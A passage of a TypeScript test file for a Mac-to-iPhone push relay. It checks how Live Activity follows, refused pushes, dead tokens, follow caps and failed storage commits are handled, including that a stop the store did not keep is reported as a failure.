		// Replaced after an update went: one follow of the project, the new one, and the relay's hold still stands.
		const { t, update } = await updated();
		assert.equal((await t.follow("p1", B)).error, undefined);
		assert.equal(t.pushes.refused(update.id, "push-limit"), true);
		assert.deepEqual(t.followed(), [`p1 ${B}`], "no second follow of the project, and not the one replaced");
		assert.deepEqual(t.kept(), [B]);
		t.pushes.needs([]);
		const from = t.state.sent.length;
		t.later(MINUTE);
		assert.deepEqual(t.of(B, from), [], "the push limit's quarter hour still holds");
		t.later(14 * MINUTE);
		assert.deepEqual(t.of(B, from).map((push) => push.event), ["update"]);
		assert.deepEqual(t.of(A, from), []);
	}
	{
		// Replaced after an idle end let it go.
		const { t, end } = await ended();
		assert.equal((await t.follow("p1", B)).error, undefined);
		assert.equal(t.pushes.refused(end.id, "push-later"), true);
		assert.deepEqual([t.followed(), t.kept()], [[`p1 ${B}`], [B]], "the end of the one replaced puts nothing back");
		await t.written();
		assert.deepEqual(t.stored(), [`p1 ${B}`]);
	}
	for (const replaced of [false, true]) {
		// At the cap: an idle end let A go, the phone followed another (on A's project, or a sixth), and the end is refused.
		const t = lateWorld();
		t.pushes.runs(new Set([1, 2, 3, 4, 5]));
		for (let n = 1; n <= 4; n++) assert.equal((await t.follow(`p${n}`, id(30 + n))).error, undefined);
		assert.equal((await t.follow("p5", A)).error, undefined);
		t.pushes.runs(new Set([1, 2, 3, 4]));
		t.later(IDLE_FOR_MS);
		const end = t.of(A).at(-1)!;
		assert.equal(end.event, "end");
		const next = replaced ? { project: "p5", activity: B } : { project: "p6", activity: C };
		assert.equal((await t.follow(next.project, next.activity)).error, undefined);
		assert.equal(t.pushes.refused(end.id, "push-later"), true);
		const want = [...[1, 2, 3, 4].map((n) => `p${n} ${id(30 + n)}`), `${next.project} ${next.activity}`];
		assert.deepEqual(t.followed(), want, "at most MAX_FOLLOWS, the new one kept");
		assert.deepEqual(t.kept().sort(), [...[1, 2, 3, 4].map((n) => id(30 + n)), next.activity].sort(), "no numbers kept for the follow not put back");
		const from = t.state.sent.length;
		t.later(2 * MINUTE);
		assert.deepEqual(t.of(A, from), []);
	}
	{
		// The same activity followed again, nothing stopped: still valid, so sent again once the hold ends, and ended by a dead token.
		const { t, update } = await updated();
		assert.equal((await t.follow("p1", A)).error, undefined);
		assert.equal(t.pushes.refused(update.id, "push-later"), true);
		assert.deepEqual(t.followed(), [`p1 ${A}`], "followed once");
		const from = t.state.sent.length;
		t.later(MINUTE);
		const again = t.of(A, from);
		assert.deepEqual(again.map((push) => push.event), ["update"], "a follow still kept is sent again after the hold");
		assert.equal(t.pushes.refused(again[0]!.id, "token-dead"), true);
		assert.deepEqual([t.followed(), t.kept()], [[], []], "and a dead token ends it");
	}
	{
		// Stopped, then the same activity followed again: the old push's missing token holds nothing of the new follow, but a
		// dead one still ends the activity it names.
		const { t, update } = await updated();
		assert.equal((await t.follow("p1", A, false)).error, undefined);
		assert.equal((await t.follow("p1", A)).error, undefined);
		assert.equal(t.pushes.refused(update.id, "no-token"), true);
		assert.deepEqual(t.followed(), [`p1 ${A}`]);
		const from = t.state.sent.length;
		t.pushes.needs([]);
		const fresh = t.of(A, from);
		assert.deepEqual(fresh.map((push) => push.event), ["update"], "the follow made since is not held for the token the old push lacked");
		assert.equal((await t.follow("p1", A, false)).error, undefined);
		assert.equal((await t.follow("p1", A)).error, undefined);
		assert.equal(t.pushes.refused(fresh[0]!.id, "token-dead"), true);
		assert.deepEqual([t.followed(), t.kept()], [[], []], "a dead token ends the activity it names");
	}
	{
		// A replacement the store did not keep: the follow stands, and its refused update goes again. Owner's decision
		// (#1254): a new follow, which replaces its project's, waits for its write; no other activity takes A's place.
		const { t, update } = await updated();
		t.store.failing = true;
		assert.match(String((await t.follow("p1", B)).error), /synthetic commit failure/);
		t.store.failing = false;
		assert.equal(t.pushes.refused(update.id, "push-later"), true);
		assert.deepEqual([t.followed(), t.kept()], [[`p1 ${A}`], [A]]);
		const from = t.state.sent.length;
		t.later(MINUTE);
		assert.deepEqual(t.of(A, from).map((push) => push.event), ["update"], "sent again once the hold ends");
	}
	{
		// A stop the store did not keep (#1254, the owner's decision): let go at once all the same, so the refused update puts
		// nothing back and nothing more goes; the next start still follows it, as stored, until a stop is written.
		const { t, update } = await updated();
		t.store.failing = true;
		assert.match(String((await t.follow("p1", A, false)).error), /synthetic commit failure/, "refused as the store's failure");
		t.store.failing = false;
		assert.equal(t.pushes.refused(update.id, "push-later"), true);
		assert.deepEqual([t.followed(), t.kept()], [[], []], "let go in memory, and the late refusal puts nothing back");
		const from = t.state.sent.length;
		t.pushes.needs([need({ projectId: "p1" }), need({ projectId: "p1" })]);
		t.later(2 * MINUTE);
		assert.deepEqual(t.of(A, from), [], "nothing more goes about it");
		assert.deepEqual(t.stored(), [`p1 ${A}`], "the store as it was");
		const restarted = world();
		restarted.pushes.load(structuredClone(t.store.stored));
		assert.deepEqual(restarted.pushes.settings("dev_a").follows.map((one) => one.activity), [A], "which the next start reads");
		assert.equal((await t.follow("p1", A, false)).error, undefined, "the stop asked again is written");
		assert.deepEqual(t.stored(), [], "and kept");
	}
	{
		// Refused while the stop's commit is held: the follow was let go at once (#1254), so nothing of it is put back.
		const { t, update } = await updated();
		let release = () => {};
		t.store.held = new Promise((resolve) => (release = resolve));
		const before = t.store.commits;
		const stop = t.follow("p1", A, false);
		await t.committing(before);
		assert.equal(t.pushes.refused(update.id, "push-later"), true);
		assert.deepEqual([t.followed(), t.kept()], [[], []], "let go at once while the stop is written, and not put back");
		t.store.held = null;
		release();
		assert.equal((await stop).error, undefined);
		assert.deepEqual([t.followed(), t.kept()], [[], []]);
		const from = t.state.sent.length;
		t.later(2 * MINUTE);
		assert.deepEqual(t.of(A, from), []);
	}
	for (const failing of [false, true]) {
		// The project goes idle while the stop's commit is held: let go at once (#1254), no end and no update goes for it,
		// whether the stop is then written or refused.
		const t = lateWorld();
		t.pushes.runs(new Set([1]));
		assert.equal((await t.follow("p1", A)).error, undefined);
		let release = () => {};
		t.store.held = new Promise((resolve) => (release = resolve));
		const before = t.store.commits;
		const stop = t.follow("p1", A, false);
		await t.committing(before);
		t.pushes.needs([need({ projectId: "p1" })]);
		t.pushes.runs(new Set());
		t.pushes.needs([]);
		t.later(IDLE_FOR_MS);
		assert.deepEqual(t.of(A), [], "nothing goes about it while the stop is written");
		t.store.held = null;
		t.store.failing = failing;
		release();
		assert.equal(String((await stop).error ?? "").includes("synthetic commit failure"), failing, "answered as its write went");
		t.store.failing = false;
		assert.deepEqual([t.followed(), t.kept()], [[], []]);
		t.later(2 * MINUTE);
		assert.deepEqual(t.of(A), [], "nor after");
		await t.written();
		assert.deepEqual(t.stored(), failing ? [`p1 ${A}`] : [], "the store as the write went");
	}
	step("a refused push about a Live Activity the phone stopped (at once, written or not) or replaced since, its change written: nothing put back, no second follow or numbers kept, at the cap or under it, the relay's hold and the clock still kept; a genuine end, a follow kept and a dead token as before");

	// Two pushes about one Live Activity awaiting pi² Remote's answers, the first refused for a dead token and then the
	// second for no token or the clock (#1254). The dead token ended the activity: the second refusal puts nothing of it
	// back, keeps no numbers and holds nothing for it, so it takes no slot; the clock's warning and the relay's hold of the
	// device's Live Activities still stand. Another device's, another activity's and a follow made after the refusal are
	// not let go with it, and an idle end refused with no dead token is still put back and ended again.
	/** An update for A handed to pi² Remote, then a second push about A a minute later, neither answered. */
	const twoAwaiting = async (second: "update" | "end") => {
		const { t, update } = await updated();
		if (second === "update") t.pushes.needs([need({ projectId: "p1" }), need({ projectId: "p1" })]);
		else {
			t.pushes.needs([]);
			t.pushes.runs(new Set());
		}
		t.later(MINUTE);
		const late = t.of(A).at(-1)!;
		assert.deepEqual([late.event, late.id === update.id], [second, false], `a second push about A, the ${second}, went`);
		return { t, first: update, late };
	};
	for (const second of ["update", "end"] as const) {
		for (const why of ["no-token", "clock"] as const) {
			const { t, first, late } = await twoAwaiting(second);
			assert.equal(t.pushes.refused(first.id, "token-dead"), true);
			assert.deepEqual([t.followed(), t.kept()], [[], []], "a dead token ends the activity");
			assert.equal(t.pushes.refused(late.id, why), true);
			const what = `the ${second} refused for ${why} after a dead token`;
			assert.deepEqual(t.followed(), [], `${what}: the activity stays ended`);
			assert.deepEqual(t.kept(), [], `${what}: no numbers kept for it`);
			assert.deepEqual(t.state.clocks, why === "clock" ? [true] : [], `${what}: the clock's warning as the refusal says`);
			// The device's Live Activities: held a minute for the clock, not at all for a missing token.
			const from = t.state.sent.length;
			t.pushes.runs(new Set([1, 2]));
			assert.equal((await t.follow("p2", B)).error, undefined);
			t.pushes.needs([need({ projectId: "p2" })]);
			assert.equal(t.of(B, from).length, why === "clock" ? 0 : 1, `${what}: the relay's hold of the device as the refusal says`);
			t.later(MINUTE);
			assert.deepEqual(t.of(B, from).map((push) => push.event), ["update"], `${what}: another follow goes once any hold ends`);
			assert.deepEqual(t.state.clocks, why === "clock" ? [true] : [], `${what}: the clock's warning still stands`);
			t.later(2 * MINUTE);
			assert.deepEqual(t.of(A, from), [], `${what}: nothing more for A, its project busy`);
			// It takes no slot: four more projects are followed beside B.
			for (let n = 3; n <= 6; n++) assert.equal((await t.follow(`p${n}`, id(40 + n))).error, undefined, `${what}: room for p${n}`);
			const want = [`p2 ${B}`, ...[3, 4, 5, 6].map((n) => `p${n} ${id(40 + n)}`)];
			assert.deepEqual(t.followed(), want, `${what}: A takes no slot`);
			await t.written();
			assert.deepEqual(t.stored(), want, `${what}: nor in the store`);
		}
	}
	{
		// Controls: the same activity's id followed by another device, and another activity of this device, each with a push
		// awaiting its answer when the dead token is refused, are not let go with it: refused for a minute, each goes again.
		const t = lateWorld(["dev_a", "dev_b"]);
		t.pushes.runs(new Set([1, 2]));
		assert.equal((await t.follow("p1", A)).error, undefined);
		assert.equal((await t.follow("p2", B)).error, undefined);
		assert.equal((await t.follow("p1", A, true, "dev_b")).error, undefined);
		t.pushes.needs([need({ projectId: "p1" }), need({ projectId: "p2" })]);
		t.later(MINUTE);
		t.pushes.needs([need({ projectId: "p1" }), need({ projectId: "p1" }), need({ projectId: "p2" }), need({ projectId: "p2" })]);
		const [firstA, lateA] = t.of(A);
		const lateB = t.of(B).at(-1)!;
		const otherA = t.of(A, 0, "dev_b").at(-1)!;
		assert.ok(firstA !== undefined && lateA !== undefined && lateB !== undefined && otherA !== undefined, "pushes about each awaiting their answers");
		assert.equal(t.pushes.refused(firstA.id, "token-dead"), true);
		assert.equal(t.pushes.refused(lateA.id, "no-token"), true);
		assert.equal(t.pushes.refused(lateB.id, "push-later"), true);
		assert.equal(t.pushes.refused(otherA.id, "push-later"), true);
		assert.deepEqual([t.followed(), t.kept()], [[`p2 ${B}`], [B]], "A ended on this device alone");
		assert.deepEqual([t.followed("dev_b"), t.kept("dev_b")], [[`p1 ${A}`], [A]], "the other device's follow of the same id stands");
		const from = t.state.sent.length;
		t.later(MINUTE);
		assert.deepEqual(t.of(B, from).map((push) => push.event), ["update"], "another activity of the device goes again after its hold");
		assert.deepEqual(t.of(A, from, "dev_b").map((push) => push.event), ["update"], "and so does the other device's");
		assert.deepEqual(t.of(A, from), [], "and nothing for the one ended");
	}
	{
		// A follow of the same activity made after the dead token's refusal is not held for the token the older push lacked,
		// and a push about it refused later is its own: sent again once its hold ends.
		const { t, first, late } = await twoAwaiting("update");
		assert.equal(t.pushes.refused(first.id, "token-dead"), true);
		assert.equal((await t.follow("p1", A)).error, undefined);
		assert.equal(t.pushes.refused(late.id, "no-token"), true);
		assert.deepEqual(t.followed(), [`p1 ${A}`], "the follow made since stands, once");
		const from = t.state.sent.length;
		t.pushes.needs([need({ projectId: "p1" })]);
		const fresh = t.of(A, from);
		assert.deepEqual(fresh.map((push) => push.event), ["update"], "and is not held for the older push's missing token");
		assert.equal(t.pushes.refused(fresh[0]!.id, "push-later"), true);
		t.later(MINUTE);
		assert.deepEqual(t.of(A, from).map((push) => push.event), ["update", "update"], "its own refused push goes again");
	}
	{
		// A genuine idle end, with an earlier push refused for a while and no dead token: put back, and ended again.
		const { t, first, late } = await twoAwaiting("end");
		assert.equal(t.pushes.refused(first.id, "push-later"), true);
		assert.equal(t.pushes.refused(late.id, "push-later"), true);
		assert.deepEqual(t.followed(), [`p1 ${A}`], "the end refused is put back");
		const from = t.state.sent.length;
		t.later(MINUTE);
		assert.deepEqual(t.of(A, from).map((push) => push.event), ["end"], "and its end goes again");
		assert.deepEqual([t.followed(), t.kept()], [[], []]);
	}
	step("two pushes about a Live Activity awaiting answers, the first refused for a dead token, then the second for no token or the clock: the activity stays ended, takes no slot and keeps no numbers, the device's hold and the clock's warning stand; another device's, another activity's and a follow made since go on, and a genuine end is put back");
}

{
	const wrong = toldUnsaved.filter(({ answer }) => !isStorageFailure(answer.error)).map(({ what, answer }) => `${what}: answered ${JSON.stringify(answer.result ?? String(answer.error))}`);
	assert.deepEqual(wrong, [], "a device's push setting the store did not keep is answered as saved (iphone.md 4.2: \"Your Mac could not save this.\")");
	step("a device's push setting the store did not keep is refused as the store's failure, at its commit and after it");
}

// ---- A phone's stop of a Live Activity an idle end let go, the end's own save failed (#1254)
//
// 7.1: an idle end lets its follow go in memory and asks a save of its own, in the background, whose failure engine.log
// alone says. 4.2: a phone's change the store did not keep is told "Your Mac could not save this." Here, on the failing
// Harness and through the feature's wired handler, the end's save fails, so the store still holds the follow, and the
// phone then stops that activity on the same failed Session: answered as kept, the stop must be what the next start reads;
// else it is refused as the store's failure. deviceRequest (remote.ts) answers `{ result }` for a handler that resolves,
// whether or not the devices' log could be written. Controls: the same on a healthy store, and an activity never followed.
{
	/** p1 busy with ACTIVITY following it, then idle IDLE_FOR_MS: its end handed to pi² Remote, its save failing if `failing`. */
	const idleEnded = async (failing: boolean) => {
		const store = await onAFailingStore();
		store.state.running = true;
		broadcast({ event: "needs", items: [] });
		await turn();
		store.feature.runsChanged!(new Set([1]));
		assert.equal((await store.call("pushes.follow", { projectId: "p1", activity: ACTIVITY, on: true }).answer).error, undefined, "followed, on a healthy store");
		store.feature.runsChanged!(new Set());
		store.storage.failing = failing;
		const from = store.lines.length;
		const realNow = Date.now;
		Date.now = () => realNow() + IDLE_FOR_MS + 1_000;
		try {
			choice!.flush();
		} finally {
			Date.now = realNow;
		}
		assert.equal(activityPushes(store.sent, ACTIVITY).at(-1)?.event, "end", "the idle project's activity ended");
		assert.deepEqual(choice!.settings("dev_a").follows, [], "and is followed no more in memory");
		if (failing) assert.ok((await store.said(from)) !== undefined, "the end's own save failed, said in engine.log");
		else assert.equal((await store.saved()).error, undefined, "the end's own save is written");
		return store;
	};
	const storedFollows = async (store: Awaited<ReturnType<typeof onAFailingStore>>) =>
		((await store.nextStart()).dev_a?.follows ?? []).map(({ projectId, activity }) => ({ projectId, activity }));
	{
		// Control: a healthy store. The end's save took the follow away, and the stop changes nothing more.
		const store = await idleEnded(false);
		try {
			assert.deepEqual(await storedFollows(store), [], "the store holds the follow no more");
			const commitsNow = store.storage.commits;
			const stop = await store.call("pushes.follow", { activity: ACTIVITY, on: false }).answer;
			assert.equal(stop.error, undefined);
			assert.deepEqual(stop.result?.follows, []);
			assert.equal(store.storage.commits, commitsNow, "a stop that changes nothing stored tries no commit");
			assert.deepEqual(await storedFollows(store), [], "nor does the next start");
			step("a phone's stop of a Live Activity an idle end let go, the end's save written: answered as kept, kept, and no commit tried");
		} finally {
			await store.close();
		}
	}
	{
		const store = await idleEnded(true);
		try {
			assert.deepEqual(await storedFollows(store), [{ projectId: "p1", activity: ACTIVITY }], "the end's save failed: the store still holds the follow");
			// An activity never followed, stopped on the failed Session: nothing of it is stored, but the last write of the whole
			// list was refused, and one can be stored all the same; one flag says so, not which follows, so it is written too.
			const commitsNow = store.storage.commits;
			const never = await store.saved();
			assert.ok(never.error instanceof SessionFailed, "refused with the failed Session's own error");
			assert.equal(store.storage.commits, commitsNow, "which reaches no store");
			assert.ok(!(await storedFollows(store)).some((one) => one.activity === NEVER_FOLLOWED), "nothing of it is stored");
			step("a phone's stop of an activity never followed, after a refused write of the whole list: written, so refused on the failed Session, with nothing of it stored");
			// The phone stops the activity the end let go, on the Session the end's save failed.
			const stop = await store.call("pushes.follow", { activity: ACTIVITY, on: false }).answer;
			const kept = (await storedFollows(store)).some((one) => one.activity === ACTIVITY);
			assert.ok(
				isStorageFailure(stop.error) || (stop.error === undefined && !kept),
				`a phone's stop of a Live Activity whose idle end's save failed is answered ${JSON.stringify(stop.result ?? String(stop.error))}, and the next start ${kept ? "still follows it" : "does not"} (iphone.md 4.2: "Your Mac could not save this.")`,
			);
			step("a phone's stop of a Live Activity an idle end let go, the end's save failed: refused as the store's failure, or kept");
			// Nothing of it comes back in memory, and another device's stop of the same id is written as any stop is meanwhile.
			assert.deepEqual(choice!.settings("dev_a").follows, [], "the refused stop puts no follow back in memory");
			assert.deepEqual(choice!.activitiesKept("dev_a"), [], "nor its numbers");
			const commitsBefore = store.storage.commits;
			const other = await store.call("pushes.follow", { activity: ACTIVITY, on: false }, "dev_b").answer;
			assert.ok(other.error instanceof SessionFailed, "another device's stop, after the refused write, is refused by the failed Session");
			assert.equal(store.storage.commits, commitsBefore, "which reaches no store");
			assert.deepEqual(choice!.settings("dev_b").follows, [], "and changes nothing in memory");
			step("after it, nothing is put back in memory, and another device's stop of the same id is written too, so refused on the failed Session");
		} finally {
			await store.close();
		}
	}
}

{
	// What the store may still hold is known from the start's read and from every committed save, a background one's too,
	// not only from a phone's own writes (#1254). On the failing Harness, through the wired handler: a follow stored before
	// the engine started, and one an idle end let go that the end's refusal put back and the background save alone stored
	// again (a phone's own change of its switches, written between, was the last write of its own and held no follow).
	// Each is then let go automatically, by an idle end or by a dead token, while the store fails, so the store still
	// holds it; the phone's stop of it is written, and refused as the store's failure, never answered as kept. Controls:
	// the same on a healthy store, where the automatic removal is written, and the stop then tries no commit.
	let ahead = 0;
	/** Looks again as the wake-up would, the clock `ms` further on than at the look before: never back, as the clock goes. */
	const flushAhead = (ms = 2 * MINUTE) => {
		ahead += ms;
		const realNow = Date.now;
		Date.now = () => realNow() + ahead;
		try {
			choice!.flush();
		} finally {
			Date.now = realNow;
		}
	};
	const storedFollows = async (store: Awaited<ReturnType<typeof onAFailingStore>>) =>
		((await store.nextStart()).dev_a?.follows ?? []).map(({ projectId, activity }) => ({ projectId, activity }));
	const p1 = [{ projectId: "p1", activity: ACTIVITY }];
	const preloaded = async () => {
		const store = await onAFailingStore({ dev_a: { ...ALL_ON, follows: [{ projectId: "p1", activity: ACTIVITY, since: Date.now() }] } });
		store.state.running = true;
		broadcast({ event: "needs", items: [] });
		await turn();
		assert.deepEqual(choice!.settings("dev_a").follows, p1, "the follow stored before the start is read");
		return store;
	};
	const restored = async () => {
		const store = await onAFailingStore();
		store.state.running = true;
		broadcast({ event: "needs", items: [] });
		await turn();
		store.feature.runsChanged!(new Set([1]));
		assert.equal((await store.call("pushes.follow", { projectId: "p1", activity: ACTIVITY, on: true }).answer).error, undefined);
		store.feature.runsChanged!(new Set());
		flushAhead();
		const end = activityPushes(store.sent, ACTIVITY).at(-1);
		assert.equal(end?.event, "end", "the idle project's activity ended");
		await store.saved();
		assert.deepEqual(await storedFollows(store), [], "and its save took the follow away");
		// The phone's own last write, before the follow is put back: it holds none.
		assert.equal((await store.call("pushes.set", { needs: false }).answer).error, undefined);
		assert.equal(choice!.refused(end!.id, "push-later"), true);
		assert.deepEqual(choice!.settings("dev_a").follows, p1, "the refused end put the follow back");
		await store.saved();
		assert.deepEqual(await storedFollows(store), p1, "and the background save alone stored it again");
		return store;
	};
	const letGo = async (store: Awaited<ReturnType<typeof onAFailingStore>>, how: "an idle end" | "a dead token", failing: boolean) => {
		const from = store.lines.length;
		if (how === "an idle end") {
			store.feature.runsChanged!(new Set());
			store.storage.failing = failing;
			// The first look may only find it idle; the second is past the idle wait and any hold.
			flushAhead();
			flushAhead();
			assert.equal(activityPushes(store.sent, ACTIVITY).at(-1)?.event, "end", "the idle project's activity ended");
		} else {
			store.feature.runsChanged!(new Set([1]));
			flushAhead();
			const update = activityPushes(store.sent, ACTIVITY).at(-1);
			assert.equal(update?.event, "update", "an update for the busy project went");
			store.storage.failing = failing;
			assert.equal(choice!.refused(update!.id, "token-dead"), true);
		}
		assert.deepEqual(choice!.settings("dev_a").follows, [], "let go in memory");
		if (failing) {
			assert.ok((await store.said(from)) !== undefined, "its own save failed, said in engine.log");
			assert.deepEqual(await storedFollows(store), p1, "so the store still holds the follow");
		} else {
			assert.equal((await store.saved()).error, undefined);
			assert.deepEqual(await storedFollows(store), [], "its own save took the follow away");
		}
	};
	for (const [origin, made] of [
		["stored before the start", preloaded],
		["put back by a refused end and stored by the background save alone", restored],
	] as const) {
		for (const how of ["an idle end", "a dead token"] as const) {
			for (const failing of [true, false]) {
				const what = `a follow ${origin}, let go by ${how}, ${failing ? "its save failed" : "its save written"}`;
				const store = await made();
				try {
					await letGo(store, how, failing);
					const commitsBefore = store.storage.commits;
					const stop = await store.call("pushes.follow", { activity: ACTIVITY, on: false }).answer;
					const stored = await storedFollows(store);
					if (failing) {
						assert.ok(
							isStorageFailure(stop.error),
							`${what}: the phone's stop is refused as the store's failure, not answered ${JSON.stringify(stop.result ?? String(stop.error))} (iphone.md 4.2: "Your Mac could not save this.")`,
						);
						assert.deepEqual(stored, p1, `${what}: the store still holds it, as the refusal says`);
						assert.deepEqual([choice!.settings("dev_a").follows, choice!.activitiesKept("dev_a")], [[], []], `${what}: nothing put back in memory`);
					} else {
						assert.equal(stop.error, undefined, `${what}: the stop is answered`);
						assert.deepEqual(stop.result?.follows, [], `${what}: with nothing followed`);
						assert.equal(store.storage.commits, commitsBefore, `${what}: the stop changes nothing stored and tries no commit`);
						assert.deepEqual(stored, [], `${what}: nor does the next start follow it`);
					}
				} finally {
					await store.close();
				}
			}
		}
	}
	step("a follow stored before the start, or put back by a refused end and stored by the background save alone, let go by an idle end or a dead token whose save failed: the phone's stop is refused as the store's failure, never answered as kept; on a healthy store it tries no commit");
}

{
	// The same with the stand-ins, which write as the engine's feature does (every save in turn, the background one with the
	// settings at its turn, and the choice told what was committed): once the store takes writes again, the stop is written
	// and kept, and then changes nothing; the end's refusal, late, puts nothing back. The end's refused save may have been
	// stored, so until a write is confirmed every stop is written, one past FOLLOW_KEPT_MS too; on a healthy store, a
	// follow the store still holds but no longer counts is a stop that changes nothing. A revoked device's stop is refused
	// (#1254).
	const A = Buffer.alloc(16, 31).toString("base64url");
	/** dev_a follows A on p1, busy, written on a healthy store. */
	const followed = async () => {
		const store = { stored: {} as Record<string, PushSettings>, failing: false, commits: 0 };
		let saving: Promise<unknown> = Promise.resolve();
		const serial = <T>(step: () => Promise<T>): Promise<T> => {
			const run = saving.then(step);
			saving = run.then(
				() => {},
				() => {},
			);
			return run;
		};
		const commit = async (all: Record<string, PushSettings>) => {
			store.commits += 1;
			if (store.failing) throw new Error("synthetic commit failure, for a device's push settings (#1254)");
			store.stored = structuredClone(all);
		};
		const box: { pushes?: Pushes } = {};
		// As the feature's: a refused background save tells the choice it may have been stored (`notWritten`).
		const saved = () =>
			void serial(async () => {
				const all = box.pushes!.all();
				try {
					await commit(all);
				} catch (error) {
					box.pushes!.notWritten();
					throw error;
				}
				box.pushes!.written(all);
			}).catch(() => {});
		const w = world({ devices: ["dev_a", "dev_b"], parts: { serial, commit, saved } });
		box.pushes = w.pushes;
		w.state.conversations.set(1, { projectId: "p1", chat: false });
		w.pushes.needs([]);
		w.pushes.runs(new Set([1]));
		await w.pushes.save("dev_a", "pushes.follow", { projectId: "p1", activity: A, on: true });
		const written = () => serial(async () => {});
		await written();
		const stop = (device = "dev_a") =>
			w.pushes.save(device, "pushes.follow", { activity: A, on: false }).then(
				(result) => ({ result, error: undefined as unknown }),
				(error: unknown) => ({ result: undefined, error }),
			);
		const stored = () => (store.stored.dev_a?.follows ?? []).map((one) => one.activity);
		return { ...w, store, stop, written, stored };
	};
	/** The same, then p1 idle: its end lets A go, and the end's own save fails, so the store still holds A. */
	const ended = async () => {
		const t = await followed();
		t.store.failing = true;
		t.pushes.runs(new Set());
		t.later(IDLE_FOR_MS);
		const end = activityPushes(t.sentOf("activity"), A).at(-1);
		assert.equal(end?.event, "end", "the idle project's activity ended");
		assert.deepEqual(t.pushes.settings("dev_a").follows, [], "and is followed no more in memory");
		await t.written();
		assert.deepEqual(t.stored(), [A], "its save failed: the store still holds it");
		return { ...t, end: end! };
	};
	{
		const t = await ended();
		let before = t.store.commits;
		const refused = await t.stop();
		assert.match(String(refused.error), /synthetic commit failure/, "on the failing store, the stop is refused with the store's own error");
		assert.equal(t.store.commits, before + 1, "after one commit tried");
		before = t.store.commits;
		// The end's save and the stop's own write were refused, and a refused write can be stored all the same: one flag, for
		// the whole list, so another device's stop of the same id is written too until a write is confirmed.
		assert.match(String((await t.stop("dev_b")).error), /synthetic commit failure/, "another device's stop of the same id is written too, and refused");
		assert.equal(t.store.commits, before + 1, "after one commit tried");
		before = t.store.commits;
		t.store.failing = false;
		const kept = await t.stop();
		assert.equal(kept.error, undefined, "once the store takes writes again, the stop is written and answered as kept");
		assert.equal(t.store.commits, before + 1);
		assert.deepEqual(t.store.stored.dev_a?.follows, [], "and the store holds the follow no more");
		before = t.store.commits;
		assert.equal((await t.stop()).error, undefined);
		assert.equal(t.store.commits, before, "a stop after it changes nothing and tries no commit");
		// The end's refusal comes late, after the stop was written: nothing of it is put back.
		assert.equal(t.pushes.refused(t.end.id, "push-later"), true);
		assert.deepEqual([t.pushes.settings("dev_a").follows, t.pushes.activitiesKept("dev_a")], [[], []], "the late refusal puts nothing back");
		await t.written();
		assert.deepEqual(t.store.stored.dev_a?.follows ?? [], [], "nor in the store");
	}
	{
		// Past 12 hours after the end's refused save: it may have been stored, so the stop is written all the same, refused
		// while the store fails, and kept once it takes writes again.
		const t = await ended();
		t.later(FOLLOW_KEPT_MS);
		let before = t.store.commits;
		assert.match(String((await t.stop()).error), /synthetic commit failure/, "past 12 hours, after a refused save, the stop is written, and refused while the store fails");
		assert.equal(t.store.commits, before + 1, "after one commit tried");
		assert.deepEqual(t.stored(), [A], "the store as it was");
		t.store.failing = false;
		before = t.store.commits;
		assert.equal((await t.stop()).error, undefined, "once the store takes writes again, the stop is written and kept");
		assert.equal(t.store.commits, before + 1);
		assert.deepEqual(t.stored(), [], "and the store holds it no more");
		before = t.store.commits;
		assert.equal((await t.stop()).error, undefined);
		assert.equal(t.store.commits, before, "then a stop changes nothing and tries no commit");
	}
	{
		// A healthy store, nothing refused: a follow the store holds past 12 hours counts no more, and its stop writes nothing.
		// The clock moves on with no look meanwhile, which would forget the follow and write that: the stop comes first.
		const t = await followed();
		t.state.clock += FOLLOW_KEPT_MS;
		assert.deepEqual(t.stored(), [A], "the store still holds the follow, past 12 hours");
		const before = t.store.commits;
		const stop = await t.stop();
		assert.equal(stop.error, undefined, "a follow the store holds past 12 hours counts no more: answered as kept");
		assert.equal(t.store.commits, before, "with no commit tried");
	}
	{
		const t = await ended();
		t.store.failing = false;
		t.pushes.forget("dev_a");
		await t.written();
		assert.match(String((await t.stop()).error), /Only a paired device/, "a revoked device's stop is refused");
		assert.equal(t.store.stored.dev_a, undefined, "and nothing of it is written");
	}
	step("a stop of a follow an idle end's failed save left stored: refused while the store fails, then written once, then a no-op; a late refusal puts nothing back; another device's written too after a refused write; past 12 hours, written after a refused save and no commit on a healthy store; revoked, refused");
}

// ---- A write of the devices' settings stored and still refused (#1254)
//
// A commit can be stored and still reject: pi-durable publishes a part whose Storage call rejected after its receipts,
// durable but refused (its spec's 10.1), and fails the Session. So a phone's follow refused as the store's failure, or a
// background save of a follow a refused end put back, may be what the next start reads, though neither memory nor what
// the choice last knew written holds it. A phone's stop of it must then be written, and refused as the store's failure
// if that fails ("Your Mac could not save this.", iphone.md 4.2, which deviceRequest in remote.ts answers only for a
// handler that rejects), never answered as kept while the next start still follows it. Here on the failing Harness,
// through the wired handler, the storage storing the commit and then throwing; then a start on what it stored.
{
	let ahead = 0;
	/** Looks again as the wake-up would, the clock `ms` further on than at the look before: never back, as the clock goes. */
	const flushAhead = (ms = 2 * MINUTE) => {
		ahead += ms;
		const realNow = Date.now;
		Date.now = () => realNow() + ahead;
		try {
			choice!.flush();
		} finally {
			Date.now = realNow;
		}
	};
	const storedFollows = async (store: Awaited<ReturnType<typeof onAFailingStore>>) =>
		((await store.nextStart()).dev_a?.follows ?? []).map(({ projectId, activity }) => ({ projectId, activity }));
	const p1 = [{ projectId: "p1", activity: ACTIVITY }];
	/** Each stop answered as kept while the next start still follows what it stopped. */
	const answeredAsKept: string[] = [];
	/** The phone stops ACTIVITY while the store holds it and the Session has failed: refused, the store and memory as they were. */
	const stopRefused = async (store: Awaited<ReturnType<typeof onAFailingStore>>, what: string) => {
		const stop = await store.call("pushes.follow", { activity: ACTIVITY, on: false }).answer;
		const stored = await storedFollows(store);
		assert.deepEqual(stored, p1, `${what}: the store still holds the follow`);
		if (!isStorageFailure(stop.error)) answeredAsKept.push(`${what}: the phone's stop is answered ${JSON.stringify(stop.result ?? String(stop.error))}, and the next start still follows it`);
		assert.deepEqual([choice!.settings("dev_a").follows, choice!.activitiesKept("dev_a")], [[], []], `${what}: nothing put back in memory`);
	};
	/** The engine started again on what the store held: it follows ACTIVITY, and the phone's stop is written and kept. */
	const restarted = async (stored: Record<string, PushSettings>, what: string) => {
		const again = await onAFailingStore(stored);
		try {
			assert.deepEqual(choice!.settings("dev_a").follows, p1, `${what}: started again, the engine follows it, as the refused stop left it`);
			const stop = await again.call("pushes.follow", { activity: ACTIVITY, on: false }).answer;
			assert.equal(stop.error, undefined, `${what}: the stop on a healthy store is written`);
			assert.deepEqual(stop.result?.follows, []);
			assert.deepEqual(await storedFollows(again), [], `${what}: and kept`);
